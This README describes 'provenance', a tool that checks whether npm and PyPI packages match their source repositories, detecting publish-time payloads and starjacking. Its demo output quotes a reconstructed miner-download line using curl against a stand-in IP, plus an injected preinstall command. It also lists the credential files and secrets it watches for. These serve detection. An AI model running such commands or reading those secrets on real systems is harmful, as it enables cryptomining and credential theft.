# provenance

**Is the package on npm or PyPI the code in its repository?** provenance downloads a release and the exact commit it was built from, then compares them file by file. It reports the install scripts, dependencies and code that only appeared at publish time, and a package whose signed build ran in a different repository than the one it advertises (starjacking). It needs nothing but Python's standard library.

[![ci](https://github.com/njuj/provenance/actions/workflows/ci.yml/badge.svg)](https://github.com/njuj/provenance/actions/workflows/ci.yml)
![python](https://img.shields.io/badge/python-3.10%2B-ffd166?labelColor=0b0f17)
![deps](https://img.shields.io/badge/dependencies-0-ffd166?labelColor=0b0f17)
![license](https://img.shields.io/badge/license-MIT-ffd166?labelColor=0b0f17)

<p align="center"><img src="docs/banner.svg" width="100%" alt="provenance: how it works"/></p>

<p align="center"><img src="docs/demo.svg" width="100%" alt="provenance running in a terminal"/></p>

Reviewers read the repository, but users install the tarball, and the most damaging supply-chain attacks live in the gap between the two:

- **event-stream (2018):** `flatmap-stream`'s npm tarball carried an encrypted payload in `index.min.js`, a file that was never in git.
- **ua-parser-js (2021):** a hijacked account published releases with a `preinstall` script that fetched a cryptominer.
- **xz-utils (2024):** the backdoor's trigger was only in the release tarballs, not in the repository.
- **ultralytics (2024):** a poisoned release workflow put a miner into the PyPI files of a repository that was clean.
- **starjacking:** a package links to a famous repository to borrow its stars and reputation. The registry never checks that link; a signed build attestation can.

```text
$ python examples/replay.py          # the npm / PyPI attacks above, rebuilt with inert payloads

 npm:flatmap-stream@0.1.1  flatmap-stream-0.1.1.tgz  ·  3 files
   source  github.com/hugeglass/flatmap-stream @ 3f2c8e1a9b7d  (gitHead recorded by npm at publish time)
   DIFFERS  the package contains code its repository does not explain
   HIGH     index.min.js: evaluates decoded data

 npm:ua-parser-js@0.7.29  ua-parser-js-0.7.29.tgz  ·  3 files
   DIFFERS  the package contains code its repository does not explain
   CRITICAL `preinstall` script added at publish time
            └ every `npm install` runs: start /B node preinstall.js & node preinstall.js (the repository has no such script)
   CRITICAL preinstall.js: runs commands or decoded code

 pypi:ultralytics@8.3.41  ultralytics-8.3.41.tar.gz  ·  3 files
   DIFFERS  the package contains code its repository does not explain
   CRITICAL ultralytics/utils/downloads.py: runs commands or decoded code
              + subprocess.Popen(['curl', '-sL', 'http://203.0.113.50/xmrig', '-o', '/tmp/ultralytics_runner'])

 pypi:fastjsonx@2.1.0  fastjsonx-2.1.0.tar.gz  ·  2 files
   source  github.com/throwaway-4412/fastjson @ 9d1e0c4b7a2f  (signed PyPI attestation (Trusted Publishing))
   DIFFERS  its signed build ran in a different repository than the one it names
   HIGH     Built from a different repository than the one it names
            └ the package points to github.com/famous-org/fastjson, but its signed build ran in github.com/throwaway-4412/fastjson
```

The real malicious versions were removed from the registries long ago, so these are reconstructions with harmless stand-in payloads, served by a local fake npm, PyPI and GitHub. The starjacking package and both repositories are fictional. On live packages it looks like this (output condensed):

```text
$ provenance left-pad pypi:requests vite

 npm:left-pad@1.3.0      MATCHES     10 identical
 pypi:requests@2.34.2    MATCHES     78 identical · 7 metadata          (commit from its signed PyPI attestation)
 npm:vite@8.3.5          CONSISTENT  20 identical · 16 built   (commit from vite's signed SLSA build provenance)
```

## Run it

```bash
pip install git+https://github.com/njuj/provenance
provenance react                    # npm, latest version
provenance npm:axios@1.7.2 pypi:requests==2.32.3
provenance mypkg --repo me/mypkg --ref main   # check your own release before (or after) you publish
provenance --json lodash            # for CI and dashboards
```

Set `GITHUB_TOKEN` if you check many packages, since tag lookups use GitHub's API. Exit codes: `0` nothing at or above `--fail-on` (default `high`), `1` findings, `2` nothing could be checked, a bad option, or an internal error (its traceback, escaped, on stderr). A package that could not be checked is shown as NOT CHECKED (`error` in the JSON) and the others decide the exit code.

## How it works

1. **Which commit.** A release is matched to the exact commit it came from, using in order: its **signed build attestation**, which names the repository, commit and workflow of the build (npm's SLSA provenance, or PyPI's Trusted Publishing attestation from PEP 740, read from the Sigstore certificate); the `gitHead` npm records at publish time; and finally the release's tag (`v1.2.3`, `1.2.3`, `name@1.2.3`, `rel_1_2_3`… then the repository's own tag list). In a monorepo, the package is found by the `name` in its `package.json`.
2. **Five piles.** Every published file is sorted into one of these:

   | pile | meaning |
   |---|---|
   | identical | byte for byte the repository's file (line endings aside) |
   | traced | built, and its source map leads back to the repository's own sources |
   | built | build output with nothing to trace it by |
   | changed | the repository has the file, but the published copy differs |
   | only in the package | code the repository does not have at all |

3. **What the code can do.** Minifiers rename variables but keep what code *does*. provenance extracts each file's capabilities: running commands, `eval` / `new Function` / `_compile`, decoding base64, hex or zlib, obfuscation, environment secrets (`NPM_TOKEN`, `AWS_*`…), sensitive paths (`~/.ssh`, `.npmrc`, browser and wallet stores), web requests, and the hosts it names. It then reports the capabilities that **nothing in the repository has**. Running commands plus a new host is critical. A new host alone in built code is low, because it usually comes from a bundled dependency.
4. **Source maps, without rebuilding.** If a built file ships a source map, the sources embedded in it must be the repository's sources. Code that maps to **no** source line is code the build did not get from the repository, and that is where an injected payload sits.
5. **The manifest.** Install scripts (`preinstall`, `install`, `postinstall`) and dependencies that appear only in the published `package.json` are reported. Per-platform binary packages pinned to the release's own version, or ones the repository's release tooling names, are recognised.

6. **Which repository.** A package can name any repository it likes, and registries do not check. When a signed attestation says the build ran somewhere else, that is reported as **high** and the files are compared with the repository that really built them. A renamed or transferred repository is not a mismatch: both names are resolved through GitHub first.

Formatting is never mistaken for an attack. A file whose added lines only reuse names and strings the repository already has is quiet: comments stripped, a version stamped in, TypeScript types removed, helpers renamed to `_foo2`.

## On real packages

I checked the latest release of **98 of the most-used packages**: 68 from npm (react, lodash, express, axios, next, vite, typescript, webpack, eslint, prettier…) and 30 from PyPI (requests, urllib3, flask, pydantic, fastapi, pytest, black…). It took about 6 minutes.

| | packages |
|---|---|
| matches: every published file is in the repository | **48** |
| consistent: built files, none able to do anything its source cannot | **50** |
| differs | **0** |

The run had no critical or high findings and one medium: `prop-types` ships a UMD bundle, `prop-types.js`, that is not in its repository and names `bugs.chromium.org`, which comes from bundled React code. Across those releases, 12,725 files were identical to the repository, 2,797 traced through source maps and 8,379 were built output. The first version flagged 17 of them. Each one led to a rule above: monorepo manifests, `_version.py` files written by setuptools-scm, comments stripped at publish, types stripped in source maps, per-platform binaries, and bundles of whole libraries.

**Signed builds on PyPI.** Of 20 popular PyPI projects checked again with attestation support (requests, urllib3, flask, pydantic, pytest, black, click, jinja2, pip, sigstore, twine…), **17** were matched to their commit through the signed Trusted Publishing attestation instead of a tag guess. The other 3 fell back to tags. All 20 came out matching or consistent, with no finding at medium or above.

## Testing

```bash
python -m unittest discover -s tests -v
```

There are 77 tests. They cover the three incidents above, starjacking on npm and on PyPI (and a renamed repository, which is not starjacking), commits read from PEP 740 attestations, 2,000 mutated certificates that must never crash the reader, code injected into a build where the source map does not explain it, a build made from a tampered source, a dependency slipped in at publish time, an obfuscated extra file, a modified file that reads `AWS_SECRET_ACCESS_KEY` and calls home, and the quiet cases: a clean package, comments stripped and a version stamped in, a monorepo, wheel versus `src/` layout, tag fallback, and a signed commit preferred over `gitHead`. [`tests/test_hardening.py`](tests/test_hardening.py) adds hostile input: decompression bombs, archive paths that an installer reads differently, oversized files, the GitHub token across redirects, dripping servers, malformed registry answers, attestations for other bytes, rate limits, quadratic-time text and terminal escape sequences. Everything runs offline against [`tests/fakeworld.py`](tests/fakeworld.py), a local npm, PyPI and GitHub. CI also checks real releases end to end.

## How sure is it

Each verdict rests on the findings listed under it. A finding names its file, what is new compared with the repository, and up to six of the lines that added it.

| verdict | what it means | what it does not mean |
|---|---|---|
| MATCHES | every published code file is byte for byte a repository file, or traces back to one through its source map | that the repository is safe to use |
| CONSISTENT | some files are build output that can do nothing the repository's code cannot | that the build was reproduced |
| DIFFERS | a finding at high or above: code, an install script, a dependency or a build file the repository does not explain, a code file too large to check, or a signed build from another repository | that it is malware: it is code nobody reviewed in the repository |
| UNVERIFIABLE | no repository snapshot could be found or read | that anything is wrong |

**Which commit.** A signed attestation is used only if its statement names the downloaded file (its sha512 on npm, its sha256 on PyPI) and its commit is a full 40-character commit id. provenance does **not** verify the attestation's signature, its certificate chain to Sigstore, its transparency-log entry or which identities may publish: npm and PyPI check those at upload. JSON says so in every report (`"signature_verified": false`, `"attestation": "matches-file"`). An attestation for other bytes is not used and is reported as medium.

**Starjacking** is high only when GitHub's API confirmed that the two repositories are different. If the API did not answer (rate limit or network), a renamed repository cannot be ruled out, so it is medium and says why. Set `GITHUB_TOKEN` to avoid this.

**Quiet by design.** Comments stripped, a version stamped in, types removed, monorepos, `_version.py` written by setuptools-scm, per-platform binary packages and bundled dependencies are not findings. A new host in built code is low, because bundled libraries name hosts.

## Safety and limits

- **Nothing is run, installed or written to disk.** Archives are read in memory; links, devices and entries outside the package are never followed. A path is read the way an installer writes it: `package//index.js` and `package/./index.js` are `index.js`. When a name appears twice, the last copy is the one an installer keeps, and it is the copy compared; the duplicate is reported.
- **Network:** only the npm, PyPI and GitHub endpoints (or the mirrors set in `PROVENANCE_*`), over http(s). Redirects to other schemes, and from https to http, are refused. `GITHUB_TOKEN` goes only to the exact GitHub API origin and is never sent along a redirect to another host. It is never printed.
- **Bounded work:**

  | limit | value |
  |---|---|
  | one download | 200 MB; stopped once 300 s have passed, however slowly the server sends (one read waits at most 60 s) |
  | one archive, unpacked | 1 GiB (the largest real repository measured, TypeScript, is 275 MB) |
  | entries in one archive | 500,000 (webpack's repository has 160,000); refusing that many takes about 30 s |
  | a zip's list of entries | 16 MB, checked before it is read |
  | one file | 20 MB. A larger code file in the package is reported as high ("too large to check"), never silently skipped |
  | text scanned or diffed | 4 MB per file. Larger files are compared byte for byte, and their lines by set |

  An archive past a limit is "NOT CHECKED" for the package, or "UNVERIFIABLE" for the repository. A malformed answer from a registry or GitHub only stops that package; the others in the run are still checked.
- **Terminal safety.** Package names, file paths, scripts and evidence lines are printed with control characters, line breaks, bidi overrides and invisible characters escaped (`\x1b`, `\u202e`). Escaping goes by Unicode category: every control, format (bidi, zero-width, tag characters), line or paragraph separator, lone surrogate and code point unassigned in the running Python's Unicode; private-use characters are not escaped. JSON output is ASCII-escaped.

## Known limits

- **It compares; it does not rebuild.** Built files without source maps are judged by what they can do, not byte for byte. That catches payloads that run commands, phone home or decode and evaluate data. A subtle logic change inside a minified bundle can still slip through.
- **If the malicious code is committed to the repository, the package matches its source.** provenance catches divergence at publish time. Reviewing the repository is still your job.
- **GitHub only.** It does not cover GitLab, Bitbucket or private registries.
- **Signatures are not verified.** It checks that an attestation names the downloaded file, then reads the repository and commit from it. It does not check the Sigstore signature itself; npm and PyPI do that at upload. Use `npm audit signatures` or `pypi-attestations verify` for that.
- **One file per PyPI release.** The sdist is compared, or a wheel when there is no sdist. Other wheels of the same release are not.
- **Case-insensitive file systems.** `Index.js` and `index.js` are two files here, but one file on Windows and macOS.
- **Hostile input inside the limits is bounded, not instant.** Measured worst cases: a 20 MB code file of 740,000 `import` words on one line takes 29 s to scan, and a gzip header with a 100 MB file name 11 s to skip. There is no time limit for a whole package.

## Layout

```
provenance/registry.py      npm and PyPI: files, repository, commit (signed attestation, gitHead, tags), starjacking
provenance/attest.py        Sigstore certificates: the build's repository, commit, ref and workflow (PEP 740)
provenance/source.py        the repository snapshot at that commit
provenance/compare.py       the five piles, the manifest, and the findings
provenance/capabilities.py  what a file can do (runs, decodes, evaluates, reads secrets, contacts)
provenance/sourcemap.py     VLQ decoding, embedded sources, unmapped code
provenance/net.py           HTTP and in-memory archives
examples/replay.py          the three incidents and starjacking, replayed locally
tests/                      unit and scenario tests against a fake npm / PyPI / GitHub
```

## License

MIT © kira
